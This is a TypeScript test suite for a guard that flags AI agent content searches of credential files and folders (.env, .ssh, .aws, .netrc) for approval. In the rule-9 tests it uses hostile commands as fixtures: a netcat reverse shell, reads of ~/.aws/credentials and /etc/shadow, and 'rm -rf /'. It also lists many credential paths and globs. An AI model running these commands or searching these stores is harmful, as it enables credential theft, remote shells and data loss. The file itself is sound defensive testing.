/**
 * #1005: a content search gets an approval card (`require_approval` /
 * `dangerous` / `touch-sensitive-path`, `readOrigin`) when the guard recognises
 * a credential file or folder in its path or its file filter, unless the call is
 * blocked or couldn't be read in full already.
 *
 * The paths of the call and the filters that select files are judged by the
 * read-path classifier (`read-secret-path.ts`). A search by file name and a
 * listing show file names, not contents, and keep their answer. The card is
 * merged into the verdict of the call: nothing that was there is lost.
 *
 * Only text is judged here. Every path is made up.
 */
import { describe, it, expect, beforeEach, afterEach } from '@jest/globals';
import {
  __furtherJudgingForTest as seam, evaluateToolCall, isContentSearchCall, isReadOriginCredentialVerdict,
  SEARCH_FILTER_KEYS, SEARCH_FILTER_MAX_CHARS, SEARCH_FILTER_MAX_DEPTH, SEARCH_FILTER_MAX_PAIRS, SEARCH_FILTER_MAX_PATTERNS,
} from '../tool-action-guard.js';
import { classifyReadPath, credentialReadFolder, PLAIN_STORE_NAMES } from '../read-secret-path.js';
import { readApprovalHash } from '../action-approvals.js';

type Args = Record<string, unknown>;
const H = '/home/u';
const A = `${H}/app`;
const seen = (tool: string, args: Args) => {
  const v = evaluateToolCall(tool, args);
  return { decision: v.decision, severity: v.severity, signals: v.signals, readOrigin: v.readOrigin };
};
const ASK = { decision: 'require_approval', severity: 'dangerous', signals: ['touch-sensitive-path'], readOrigin: true };
const ALLOW = { decision: 'allow', severity: 'benign', signals: [], readOrigin: undefined };
const HELD = { decision: 'require_approval', severity: 'dangerous', signals: ['invalid-tool-input', 'command-evidence-unscannable'], readOrigin: undefined };
const grep = (path?: unknown, glob?: unknown, more: Args = {}): Args => ({
  pattern: 'x', ...(path === undefined ? {} : { path }), ...(glob === undefined ? {} : { glob }), ...more,
});
/** One expectation per input, with the input in the failure text. */
const each = (want: object, inputs: Args[], tool = 'Grep') => {
  for (const a of inputs) expect({ a, v: seen(tool, a) }).toEqual({ a, v: want });
};

describe('rule 1: which tools search inside files', () => {
  const NAMES = ['grep', 'Grep', 'GREP', 'search', 'grep_search', 'search_file_content', 'ripgrep', 'rg',
    'mcp__x__grep', 'mcp__x__search', 'mcp__x__grep_search', 'mcp__x__search_file_content', 'mcp__x__ripgrep', 'mcp__x__rg'];
  it.each(NAMES)('%s: a store path and a store filter ask, an ordinary search does not', tool => {
    expect(seen(tool, grep(`${H}/.npmrc`))).toEqual(ASK);
    expect(seen(tool, grep(`${H}/.aws`))).toEqual(ASK);
    expect(seen(tool, grep(A, '.env'))).toEqual(ASK);
    expect(seen(tool, grep(A, '*.ts'))).toEqual({ ...ALLOW, severity: seen(tool, grep(A)).severity });
    expect(seen(tool, grep(A)).decision).toBe('allow');
  });

  it('search_files: only the bare name, and only while target is not files', () => {
    each(ASK, [
      { pattern: 'x', path: `${H}/.npmrc` }, { pattern: 'x', path: `${H}/.aws` }, { pattern: 'x', path: A, file_glob: '.env' },
      { pattern: 'x', target: 'content', path: A, file_glob: '*.{ts,env}' },
    ], 'search_files');
    for (const [tool, args] of [
      ['search_files', { pattern: '.env', target: 'files', path: A }],
      ['search_files', { pattern: '*', target: 'files', path: A, file_glob: '.env' }],
      ['search_files', { pattern: '*', target: 'files', path: `${H}/.aws` }],
      ['search_files', { pattern: 'x', path: A, file_glob: '*.py' }],
      ['mcp__fs__search_files', { pattern: '.env', path: A }],
      ['mcp__fs__search_files', { pattern: 'x', path: `${H}/.npmrc` }],
      ['mcp__fs__search_files', { pattern: 'x', path: A, file_glob: '.env' }],
    ] as Array<[string, Args]>) {
      const v = evaluateToolCall(tool, args);
      expect({ tool, args, d: v.decision, r: v.readOrigin }).toEqual({ tool, args, d: 'allow', r: undefined });
    }
  });

  it('rule 8: a search by name and a listing keep their answer', () => {
    for (const [tool, args] of [
      ['Glob', { pattern: '**/.env' }], ['Glob', { pattern: '*', path: `${H}/.ssh` }], ['LS', { path: `${H}/.ssh` }],
      ['find', { pattern: '.env', path: `${H}/.aws` }], ['list_files', { path: `${H}/.aws` }], ['ls', { path: `${H}/.npmrc` }],
      ['web_search', { query: '.env' }],
    ] as Array<[string, Args]>) {
      expect({ tool, c: isContentSearchCall(tool, args) }).toEqual({ tool, c: false });
      expect({ tool, v: seen(tool, args) }).toEqual({ tool, v: ALLOW });
    }
  });

  it('the searched text is never a path', () => {
    each(ALLOW, [{ pattern: '.env', path: A }, { pattern: '~/.ssh/id_rsa', path: A }]);
    each(ALLOW, [{ query: '.aws/credentials', path: A }], 'search');
  });
});

describe('rule 2: the path is a credential store', () => {
  it.each([
    `${H}/.env`, `${A}/.env.local`, `${H}/.ssh/id_rsa`, `${H}/.aws/credentials`, `${H}/.netrc`, `${H}/.kube/config`,
    `${H}/.docker/config.json`, '~/.npmrc', '$HOME/.netrc', '${HOME}/.netrc', `${A}/../.env`, `${A}/./.env`,
    '/proc/self/root/home/u/.env', 'C:\\Users\\u\\.npmrc', '%USERPROFILE%\\.npmrc', 'file:///home/u/.netrc', '.env', '/run/secrets/db',
  ])('%s', path => {
    each(ASK, [grep(path), grep(path, '!.env'), grep(path, '*.ts')]);
  });

  it('every path key and paths[] count, in any order', () => {
    for (const k of ['path', 'file_path', 'directory', 'filename', 'absolute_path']) each(ASK, [{ pattern: 'x', [k]: `${H}/.netrc` }]);
    each(ASK, [
      { pattern: 'x', paths: [A, `${H}/.netrc`] }, { pattern: 'x', paths: [`${H}/.netrc`, A] },
      { pattern: 'x', paths: [A, `${H}/.ssh`] }, { pattern: 'x', paths: `${H}/.netrc` },
      { pattern: 'x', paths: [A, H], glob: '.kube/config' },
    ]);
    each(ALLOW, [{ pattern: 'x', paths: [A, `${H}/lib`] }, { pattern: 'x', paths: [] }]);
  });

  it('a path input of the wrong type, or over budget, is held as on a file read', () => {
    each(HELD, [{ pattern: 'x', paths: { a: 1 } }, { pattern: 'x', paths: [A, 7] }, { pattern: 'x', paths: Array.from({ length: 257 }, () => A) }]);
    each({ ...HELD, signals: ['invalid-tool-input', 'type-coercion', 'command-evidence-unscannable'] }, [grep(7)]);
    expect(evaluateToolCall('Grep', { pattern: 'x', paths: 7 }).reason).toContain('read paths[] exceeds the scan budget');
  });

  it('rule 6: every output mode asks', () => {
    each(ASK, ['content', 'count', 'files_with_matches'].map(m => grep(`${H}/.env`, undefined, { output_mode: m })));
  });

  it('a path that is no store keeps the allow', () => {
    each(ALLOW, [A, H, '/', '.', '/etc', `${H}/.config`, `${A}/README.md`, `${A}/src`].map(p => grep(p)));
  });
});

describe('rule 3: the path is a credential folder', () => {
  const FOLDERS: Array<[string, string]> = [
    [`${H}/.ssh`, '.ssh'], [`${H}/.ssh/`, '.ssh'], ['~/.ssh', '.ssh'], ['$HOME/.ssh', '.ssh'], [`${H}/x/../.ssh`, '.ssh'],
    ['/proc/self/root/home/u/.ssh', '.ssh'], ['/root/.ssh', '.ssh'], ['/srv/deploy/.ssh', '.ssh'],
    [`${H}/.aws`, '.aws'], [`${H}/.aws/sso`, '.aws'], [`${H}/.aws/sso/cache`, '.aws'], [`${H}/.aws/sso/config`, '.aws'], ['C:\\Users\\u\\.aws', '.aws'],
    [`${H}/.azure`, '.azure'], [`${H}/.config/gcloud`, 'gcloud'], [`${H}/.config/gcloud/configurations`, 'gcloud'],
    ['%APPDATA%\\gcloud', 'gcloud'], [`${H}/.gnupg`, '.gnupg'], [`${H}/.gnupg/private-keys-v1.d`, '.gnupg'],
    [`${H}/.password-store`, '.password-store'], [`${H}/.password-store/site.test`, '.password-store'], [`${H}/.password-store/.aws/config`, '.password-store'],
    [`${H}/.passage`, '.passage'], [`${H}/.local/share/gopass`, 'gopass'], [`${H}/.local/share/gopass/stores/root`, 'gopass'],
    [`${H}/secret`, 'secret'], [`${H}/secrets`, 'secrets'],
    ['/run/secrets', 'secrets mount'], ['/var/run/secrets', 'secrets mount'], ['/etc/secrets', 'secrets mount'], ['/mnt/ci-secrets', 'secrets mount'],
    [`${H}/Library/Keychains`, 'keychains'], [`${H}/.local/share/keyrings`, 'keyrings'], [`${H}/.local/share/kwalletd`, 'kwalletd'], [`${H}/.local/share/keyrings/old`, 'keyrings'],
    [`${H}/.kube`, '.kube'], [`${H}/.docker`, '.docker'], [`${H}/.config/gh`, '.config/gh'],
  ];
  it.each(FOLDERS)('%s asks, with any filter', (path, name) => {
    expect(credentialReadFolder(path)).toBe(name);
    each(ASK, [grep(path), grep(path, '*.ts'), grep(path, '!id_rsa'), grep(path, '*.pub')]);
    expect(evaluateToolCall('Grep', grep(path)).reason).toContain(`search of a credential folder (${name}) requires approval`);
  });

  it('a settings, public-key or source name that is written as a folder is one', () => {
    for (const p of ['.aws/config', '.azure/config', '.gnupg/settings.conf', '.ssh/config', '.ssh/id_rsa.pub', '.aws/src.ts']) {
      const win = p.replace('/', '\\');
      each(ALLOW, [grep(`${H}/${p}`), { pattern: 'x', paths: [A, `${H}/${p}`] }]);
      for (const end of ['/', '//', '/.', '/./', '\\', '/x/..', '/ ']) each(ASK, [grep(`${H}/${p}${end}`), { pattern: 'x', paths: [A, `${H}/${p}${end}`] }]);
      each(ASK, [grep(`file:///home/u/${p}/`), grep(`"${H}/${p}/"`), grep(`C:\\Users\\u\\${win}\\`)]);
    }
    for (const end of ['/', '/.']) each(ALLOW, [A, `${A}/src`, `${H}/.config`, `${H}/.kube/cache`, `${A}/keyrings`, `${A}/config`, `${H}/.ssh/..`, `${A}/.env.example`].map(p => grep(p + end)));
  });

  it('.secret and .secrets ask as the store the file rules already name', () => {
    each(ASK, [`${A}/.secrets`, `${A}/.secret`, `${A}/.secrets/db`].map(p => grep(p)));
    expect(credentialReadFolder(`${A}/.secrets`)).toBe('.secrets');
  });

  it.each([
    // Excluded by the file rules, or a plain settings file.
    `${H}/.ssh/config`, `${H}/.ssh/known_hosts`, `${H}/.ssh/id_rsa.pub`, `${H}/.aws/config`, `${H}/.azure/config`, `${H}/.gnupg/gpg.conf`,
    // Folders that count only as themselves.
    `${H}/.kube/cache`, `${H}/.docker/cli-plugins`, `${H}/.config/gh/extensions`,
    // Not on the list.
    H, `${H}/.config`, `${H}/.cargo`, `${H}/.gem`, `${H}/.m2`, `${H}/.gradle`, `${H}/.local/share`, '/etc/apt/keyrings', '/usr/share/keyrings', `${A}/keyrings`, `${A}/gcloud`, `${A}/src/ssh`,
    `${H}/.config/google-chrome/Default`, `${H}/.ssh/..`, '/run', '/mnt',
  ])('%s keeps the allow', path => {
    expect(credentialReadFolder(path)).toBeNull();
    each(ALLOW, [grep(path), grep(path, '*.ts')]);
  });
});

describe('rules 4 and 5: the filter', () => {
  it.each(SEARCH_FILTER_KEYS.map(k => [k]))('%s, as a string or a list', key => {
    for (const tool of ['Grep', 'grep_search', 'mcp__x__search']) {
      for (const f of ['.env', ['*.ts', '.env'], ['.env', '*.ts']]) expect({ tool, f, v: seen(tool, { pattern: 'x', path: A, [key]: f }) }).toEqual({ tool, f, v: ASK });
      for (const f of ['*.ts', ['*.ts', '!.env'], [], null, '']) expect({ tool, f, d: evaluateToolCall(tool, { pattern: 'x', path: A, [key]: f }).decision }).toEqual({ tool, f, d: 'allow' });
    }
  });

  it('keys that exclude, and the file type, are not looked at', () => {
    for (const k of ['exclude', 'exclude_pattern', 'excludePattern', 'type']) each(ALLOW, [grep(A, undefined, { [k]: '.env' })]);
  });

  it.each([
    // No wildcard in the name.
    '.env', '/.env', '**/.env', 'config/.env.production', 'id_rsa', 'credentials', '.aws/credentials', '.netrc', '*/.npmrc',
    // Only wildcards: the folder in front.
    '**/.ssh/**', '.aws/**', '.aws/**/*', '**/.aws/*', '.ssh/*.*', '.gnupg/????', '/run/secrets/*',
    // A wildcard beside letters.
    '*.env', '.env.*', '*.kdbx', '.env*', '*.env*', '**/.env*', '.env*.local', '*.env.*', '*.env.local', 'prod.env*', '*prod.env*', 'secrets/.env*', '**/secrets/.env*', '.ssh/id_*', '.aws/cred*', '.ssh/work*', '.secrets/*.json', '/run/secrets/*.json',
    // One character at a time.
    '.aws/src/credential?', '.azure/tests/credentia[lx]?', '.aws/test/id_rs?',
    '.e?v', '?env', '.npmr?', '.[e]nv', '.[a-z]nv', '[.]env', 'id_rs?', 'credential?', '.[!a]nv', '.np[a-z]rc', '.en[-v]', '.E[M-O]V', '.[!A-Z]nv', '.[!E]nv', '.[Y-f]nv',
    // A set of one character is that character.
    '.env[.]local', '*.kdb[x]', '.[a]ws/**', '[.][e][n][v]', '.e[n]v*', 'Login[ ]Data', '**/Login\\ Data',
    // Braces.
    '{.env,*.ts}', '*.{env,ts}', '*.{ts,env}', '{package.json,.npmrc}', '{a,{b,.env}}', '.{npm,net}rc', '{.env}', '{[,],.env}', '{[}],.env}',
    // A `!` inside a brace is a letter.
    '{!backup.env,README.md}', '{!.env,*.ts}', '{*.ts, !.env}',
    // Several patterns, in both orders.
    '*.ts,.env', '.env,*.ts', '*.ts .env', '.env *.ts', '!*.md .env', '.env !*.md',
    // A set with one character that gives a store.
    '.env.[jt]sx[xy]', '.env.[jt]son', '.env.[!e]xample', '.gnupg/*.con[fg]', '.[\\^e]nv', '.[e\\-]nv', '.env.[a-z]s',
    // A backslash as an escape and as a folder mark.
    '.ssh\\[a-z]*', '.aws\\{a,b}*',
    '\\.env', '.aws\\credentials', '.aws\\*', '{a\\},.env}', '{[{],.env}', '[{],.env',
  ])('%s asks', glob => {
    each(ASK, [grep(A, glob), grep(undefined, glob)]);
  });

  it.each([
    '*', '**', '**/*', '*.ts', '*.{ts,tsx}', '*.json', '*.pem', '*.key', 'id_*', '*credential*', '*credentials*', '*secret*', '????', '?', '*.*', '.*',
    '!.env', '!.env !.npmrc', '!.env,!.npmrc', '!{.env,.npmrc}', '!**/.ssh/**', '!*.env', '*.ts !.env', '!.env *.ts',
    '.env.example', '.env.example*', '.env.*.example', '*.env.ts', '.env*.ts', '{README.md,*.ts}', 'environment*', 'env*', '*environment*',
    // A name that can neither start nor end with `.env`.
    'docker-compose.env*.yml', 'tsconfig.env*.json', 'webpack.env*.json', '*config.env*.json', 'app.env.*.yaml',
    'example.env*', 'src/**', '[a-z]*', '??v', '.ssh/*.pub', 'keyrings/*.gpg', '{', '}', '{}', ',', ' ', '!', '{a,b', 'package.json',
    // A set that can't be the letter of the store name, and structure inside a set.
    '.[ab]nv', '.np[!m]rc', '.[!e]nv', '.[^e]nv', '.en[z-a]', '.\uE002nv', '[a-z]x.ts,.\uE002nv', '[a,.env,z]', '![a,.env,z]', 'app/[id]/*.ts', 'app/[...slug]/page.tsx',
    // The settings files directly in a credential folder.
    '.gnupg/*.conf', '**/.GNUPG/g*.conf', '.gnupg/*.con[fF]',
    // A set whose every character gives a source or template name.
    '**/.env*.[jt]s', '*.env.[jt]s', '*.env.[cm][jt]s', '.env.examp[lL]e', '.env.examp[l-l]e', '**/.env.[eE]xample', '.ssh/*.[pP]ub',
    // An escaped blank or comma in a pattern that excludes, and an escaped character of a set.
    '!**/folder\\ .env', '!**/folder\\,.env', '!a\\ b/.env', '.[\\^d]nv', '.[a\\-f]nv',
  ])('%s keeps the allow', glob => {
    each(ALLOW, [grep(A, glob), grep(undefined, glob)]);
  });

  it('a folder counts as one, whatever its name', () => {
    each(ASK, ['.gnupg/settings.conf/*', '.gnupg/*.conf/**', '.gnupg/{settings.conf,profiles.conf}/**', '.gnupg/settings.conf/*.conf', '.aws/config/*', '.ssh/old.pub/**'].map(f => grep(A, f)));
  });

  it('a set is opened a bounded number of times, and past that the filter asks', () => {
    each(ALLOW, [grep(A, `{${Array.from({ length: 64 }, (_, i) => `.env.a${i}*.[jt]s`).join(',')}}`)]);
    each(ASK, [grep(A, `{${Array.from({ length: 200 }, (_, i) => `.env.a${i}*.[jt]s`).join(',')}}`), grep(A, `.env.${'[ab]'.repeat(900)}`)]);
  });

  it('a settings name is free only directly in its folder', () => {
    each(ASK, ['.gnupg/*', '.gnupg/s*', '.gnupg/*.gpg', '.gnupg/**/*.conf', '.gnupg/sub/*.conf', '.aws/*.conf', '.aws/config*', '.aws/config?', '.aws/confi?', '.password-store/.gnupg/*.conf', '.secrets/.gnupg/*.conf', '.gnupg/a/.gnupg/*.conf'].map(f => grep(A, f)));
  });

  it('a pattern is also judged joined to the path', () => {
    each(ASK, [grep(H, '.kube/config'), grep(`${H}/.config`, 'gh/hosts.yml'), grep(H, 'secrets/**'), grep('~', '.docker/*'), grep('C:\\Users\\u', '.kube/*')]);
    each(ASK, [grep(H, '.kube/conf*'), grep(H, 'secrets/*.json')]);
  });

  it('every plain store name is a store of the file rules', () => {
    for (const n of PLAIN_STORE_NAMES) expect({ n, k: classifyReadPath(n).kind }).toEqual({ n, k: 'store' });
  });

  it('rule 7: a template as the path or the filter keeps the allow', () => {
    each(ALLOW, [grep(`${H}/.env.example`), grep(`${A}/.env.template`), grep(A, '.env.sample'), grep(A, '{.env.example,*.ts}')]);
  });
});

describe('rule 4: a filter that is not judged in full is held', () => {
  const deep = (n: number, inner: string) => `${'{a,'.repeat(n)}${inner}${'}'.repeat(n)}`;
  const lot = (n: number) => Array.from({ length: n }, (_, i) => `f${i}.x`).join(',');
  it.each([
    ['too long', 'a'.repeat(SEARCH_FILTER_MAX_CHARS + 1)],
    ['too long over a list', Array.from({ length: 5 }, () => 'a'.repeat(1000))],
    ['too many patterns', lot(SEARCH_FILTER_MAX_PATTERNS + 1)],
    ['too many patterns from a short text', '{a,b}'.repeat(9)],
    ['far too many patterns from a short text', '{a,b}'.repeat(800)],
    ['too deep', deep(SEARCH_FILTER_MAX_DEPTH + 1, 'b')],
    ['a number', 7], ['an object', { a: '.ts' }], ['a boolean', true], ['a list with a number', ['*.ts', 1]],
  ] as Array<[string, unknown]>)('%s', (_label, glob) => {
    each(HELD, [grep(A, glob)]);
    expect(evaluateToolCall('Grep', grep(A, glob)).reason).toContain('the file filter of the search');
  });

  it('at the limits it is judged', () => {
    each(ALLOW, [grep(A, 'a'.repeat(SEARCH_FILTER_MAX_CHARS)), grep(A, lot(SEARCH_FILTER_MAX_PATTERNS)), grep(A, '{a,b}'.repeat(8)), grep(A, deep(SEARCH_FILTER_MAX_DEPTH, 'b'))]);
    each(ASK, [grep(A, `${lot(SEARCH_FILTER_MAX_PATTERNS - 1)},.env`), grep(A, deep(SEARCH_FILTER_MAX_DEPTH, '.env'))]);
  });

  it('a pattern that excludes is not opened', () => {
    each(ALLOW, [grep(A, `!${'{a,b}'.repeat(12)}`)]);
  });

  it('a store path keeps its card and gains the codes', () => {
    const v = evaluateToolCall('Grep', grep(`${H}/.netrc`, 7));
    expect({ d: v.decision, s: v.severity, o: v.readOrigin }).toEqual({ d: 'require_approval', s: 'dangerous', o: true });
    expect(v.signals).toEqual(['touch-sensitive-path', 'invalid-tool-input', 'command-evidence-unscannable']);
    expect(v.reason).toContain('search of a credential store (named-store)');
  });

  it('many paths with many patterns are held', () => {
    const paths = Array.from({ length: 256 }, (_, i) => `${A}/d${i}`);
    expect(seen('Grep', { pattern: 'x', paths, glob: `${'{a,b}'.repeat(8)}${'x'.repeat(4000)}` })).toEqual(HELD);
    const n = SEARCH_FILTER_MAX_PAIRS / 256;
    expect(seen('Grep', { pattern: 'x', paths, glob: lot(n) })).toEqual(ALLOW);
    expect(seen('Grep', { pattern: 'x', paths, glob: lot(n + 1) })).toEqual(HELD);
  });

  it('few pairs with very long patterns are held too', () => {
    const paths = Array.from({ length: 256 }, (_, i) => `${A}/d${i}`);
    expect(4 * paths.length).toBeLessThan(SEARCH_FILTER_MAX_PAIRS);
    expect(seen('Grep', { pattern: 'x', paths, glob: `${'x'.repeat(3800)}{1,2,3,4}` })).toEqual(HELD);
    expect(seen('Grep', { pattern: 'x', paths, glob: `${'x'.repeat(38)}{1,2,3,4}` })).toEqual(ALLOW);
  });
});

describe('rule 9: the card', () => {
  // A later reading of a command has a time limit, so the clock is set by the test.
  const realNow = seam.now;
  beforeEach(() => { seam.now = () => 0; });
  afterEach(() => { seam.now = realNow; });

  it('names the class or the folder, the action and the text that matched', () => {
    const store = evaluateToolCall('Grep', grep(`${H}/.netrc`));
    expect(store.reason).toMatch(/^search of a credential store \(named-store\) requires approval \[/);
    expect(store.action).toBe('access_secret_path');
    expect(store.matches).toEqual([{ signal: 'touch-sensitive-path', span: `${H}/.netrc` }]);
    expect(isReadOriginCredentialVerdict(store)).toBe(true);
    const filter = evaluateToolCall('Grep', grep(A, '*.{ts,env}'));
    expect(filter.reason).toMatch(/^search of a credential store \(env-file\) requires approval \[/);
    expect(filter.matches).toEqual([{ signal: 'touch-sensitive-path', span: '*.env' }]);
    const folder = evaluateToolCall('Grep', grep(A, '.aws/**'));
    expect(folder.reason).toMatch(/^search of a credential folder \(\.aws\) requires approval \[/);
  });

  it('a set of several characters is shown as one wildcard, and the marks of the filter reader are never shown', () => {
    const shown = (glob: string) => evaluateToolCall('Grep', grep(A, glob)).matches;
    expect(shown('.np[a-z]rc')).toEqual([{ signal: 'touch-sensitive-path', span: '.np?rc' }]);
    for (const mark of ['\uE000', '\uE001', '\uE002', '\uE003', '\uE004']) expect(JSON.stringify(shown(`${mark}[a-z].env`))).not.toMatch(/[\uE000-\uF8FF]/);
    expect(shown('\uE002\uF8FF.env')).toEqual([{ signal: 'touch-sensitive-path', span: '.env' }]);
  });

  it('the shown text is short and has single blanks', () => {
    const v = evaluateToolCall('Grep', grep(`${H}/a \n\t b/${'d'.repeat(200)}/.env`));
    const span = v.matches?.[0].span ?? '';
    expect(span.startsWith(`${H}/a b/ddd`)).toBe(true);
    expect(span.length).toBeLessThanOrEqual(80);
  });

  it('a card that is already on the call keeps its signals and its reason', () => {
    const config = { pattern: 'x', path: '~/.shieldcortex/config.json' };
    const alone = evaluateToolCall('mcp__x__grep_search', config);
    expect(alone.signals).toEqual(['touch-guard-config']);
    const both = evaluateToolCall('mcp__x__grep_search', { ...config, glob: '.env' });
    expect(both.signals).toEqual(['touch-guard-config', 'touch-sensitive-path']);
    expect({ r: both.reason, a: both.action, o: both.readOrigin }).toEqual({ r: alone.reason, a: alone.action, o: true });

    const command = { pattern: 'x', path: A, command: 'nc -e /bin/sh h 4444' };
    const cmd = evaluateToolCall('mcp__x__grep_search', command);
    expect(cmd.signals).toEqual(['reverse-shell']);
    const joined = evaluateToolCall('mcp__x__grep_search', { ...command, glob: '.env' });
    expect(joined.signals).toEqual(['reverse-shell', 'touch-sensitive-path']);
    expect(joined.reason).toBe(cmd.reason);
  });

  it('a card on another credential path keeps its reason and its match beside ours', () => {
    const args = { pattern: 'x', path: A, command: 'cat ~/.aws/credentials' };
    const alone = evaluateToolCall('mcp__x__grep_search', args);
    expect(alone.signals).toEqual(['touch-sensitive-path']);
    const both = evaluateToolCall('mcp__x__grep_search', { ...args, glob: '.env' });
    expect(both.signals).toEqual(['touch-sensitive-path']);
    expect(both.reason).toMatch(/^search of a credential store \(env-file\)/);
    expect(both.reason).toContain(`; also ${alone.reason}`);
    expect(both.matches).toEqual([{ signal: 'touch-sensitive-path', span: '.env' }, ...(alone.matches ?? [])]);
  });

  it.each([
    ['cat .env', '**/.env', [{ signal: 'touch-sensitive-path', span: '**/.env' }]],
    ['cat /etc/shadow', '/etc/shadow', []],
  ] as Array<[string, string, object[]]>)('beside %s, the filter %s adds its reason, and its match unless the text is equal', (command, glob, ours) => {
    const args = { pattern: 'x', path: A, command };
    const alone = evaluateToolCall('mcp__x__grep_search', args);
    const both = evaluateToolCall('mcp__x__grep_search', { ...args, glob });
    expect(alone.matches).toHaveLength(1);
    expect(both.matches).toEqual([...ours, ...(alone.matches ?? [])]);
    expect(both.reason).toMatch(/^search of a credential store/);
    expect(both.reason.endsWith(`; also ${alone.reason}`)).toBe(true);
    expect({ d: both.decision, s: both.severity, g: both.signals, a: both.action }).toEqual({ d: alone.decision, s: alone.severity, g: alone.signals, a: alone.action });
  });

  it.each(['sudo true', 'sudo cat /etc/shadow'])('beside %s, the older reason stays in front, and both matches are there', command => {
    const args = { pattern: 'x', path: A, command };
    const alone = evaluateToolCall('mcp__x__grep_search', args);
    const both = evaluateToolCall('mcp__x__grep_search', { ...args, glob: '.env' });
    expect({ d: both.decision, r: both.reason, a: both.action }).toEqual({ d: 'require_approval', r: alone.reason, a: alone.action });
    expect(both.signals).toEqual([...new Set([...alone.signals, 'touch-sensitive-path'])]);
    expect(both.matches).toEqual([...(alone.matches ?? []), { signal: 'touch-sensitive-path', span: '.env' }]);
  });

  // The comment mark makes the guard read the command twice, and only the second reading finds something.
  it.each([
    ["printf '%s # note' x; sudo true", 'privilege-escalation'], ["printf '%s # note' x; nc -e /bin/sh h 4444", 'reverse-shell'],
  ])('what only a later reading finds stays a signal: %s', (command, signal) => {
    for (const tool of ['mcp__x__grep_search', 'mcp__x__search', 'search_files']) {
      const args = { pattern: 'x', path: A, command };
      const alone = evaluateToolCall(tool, args);
      expect(alone.signals).toContain(signal);
      for (const glob of ['.env', 7]) {
        const both = evaluateToolCall(tool, { ...args, glob });
        expect(both.signals).toEqual(expect.arrayContaining(alone.signals));
        expect(both.matches).toEqual(expect.arrayContaining(alone.matches ?? []));
        expect(both.reason).toContain(alone.reason);
      }
    }
  });

  it('an allow with a signal keeps its reason beside ours', () => {
    const args = { query: 'x', path: A, command: 'git checkout topic' };
    const alone = evaluateToolCall('mcp__x__search', args);
    expect({ d: alone.decision, s: alone.signals }).toEqual({ d: 'allow', s: ['git-mutate'] });
    const both = evaluateToolCall('mcp__x__search', { ...args, glob: '.env' });
    expect(both.signals).toEqual(['git-mutate', 'touch-sensitive-path']);
    expect(both.reason).toMatch(/^search of a credential store \(env-file\)/);
    expect(both.reason.endsWith(`; also ${alone.reason}`)).toBe(true);
    for (const wrong of [{ glob: 7 }, { paths: { a: 1 } }]) {
      const held = evaluateToolCall('mcp__x__search', { ...args, ...wrong });
      expect({ d: held.decision, a: held.action, s: held.signals }).toEqual({ d: 'require_approval', a: 'invalid_tool_input', s: ['git-mutate', 'invalid-tool-input', 'command-evidence-unscannable'] });
      expect(held.reason).toMatch(/^tool input rejected: /);
      expect(held.reason.endsWith(`; also ${alone.reason}`)).toBe(true);
    }
  });

  it.each([
    ['reviewedScripts', 'bash /fixture/a.sh'], ['expandedSubstitutions', 'bash -c "$(cat /fixture/a.sh)"'],
  ] as Array<['reviewedScripts' | 'expandedSubstitutions', string]>)('the record %s stays on the call', (record, command) => {
    const options = { resolveScriptSource: () => 'echo fixture', isReviewedScript: () => true };
    const args = { pattern: 'x', path: A, command };
    for (const tool of ['mcp__x__grep_search', 'search_files']) {
      const alone = evaluateToolCall(tool, args, undefined, options);
      expect(alone[record]?.length).toBeGreaterThan(0);
      for (const more of [{ glob: '.env' }, { glob: 7 }, { paths: { a: 1 } }]) {
        const both = evaluateToolCall(tool, { ...args, ...more }, undefined, options);
        expect(both.decision).toBe('require_approval');
        expect(both[record]).toEqual(alone[record]);
      }
    }
  });

  it('a memory-directive hold on the call keeps its signal, its reason and its action', () => {
    const edits = Array.from({ length: 10_001 }, () => ({}));
    const alone = evaluateToolCall('mcp__x__grep_search', { pattern: 'x', path: A, edits });
    expect(alone.signals).toEqual(['memory-directive']);
    const both = evaluateToolCall('mcp__x__grep_search', { pattern: 'x', path: A, edits, glob: '.env' });
    expect(both.signals).toEqual(['memory-directive', 'touch-sensitive-path']);
    expect({ r: both.reason, a: both.action, o: both.readOrigin }).toEqual({ r: alone.reason, a: alone.action, o: true });
  });

  it('a block on the call stays the block', () => {
    const args = { pattern: 'x', path: A, command: 'rm -rf /' };
    const alone = evaluateToolCall('mcp__x__grep_search', args);
    expect(alone.decision).toBe('block');
    const both = evaluateToolCall('mcp__x__grep_search', { ...args, glob: '.env' });
    expect({ d: both.decision, s: both.signals, r: both.reason }).toEqual({ d: 'block', s: alone.signals, r: alone.reason });
  });

  it('the approval hash differs with each field of a search', () => {
    const base = grep(A, '.env', { output_mode: 'content' });
    const h = readApprovalHash('Grep', base, A);
    expect(h).toMatch(/^[0-9a-f]{64}$/);
    expect(readApprovalHash('Grep', { ...base }, A)).toBe(h);
    for (const other of [{ ...base, glob: '.env*' }, { ...base, path: H }, { ...base, pattern: 'y' }, { ...base, output_mode: 'count' }]) {
      expect(readApprovalHash('Grep', other, A)).not.toBe(h);
    }
  });
});
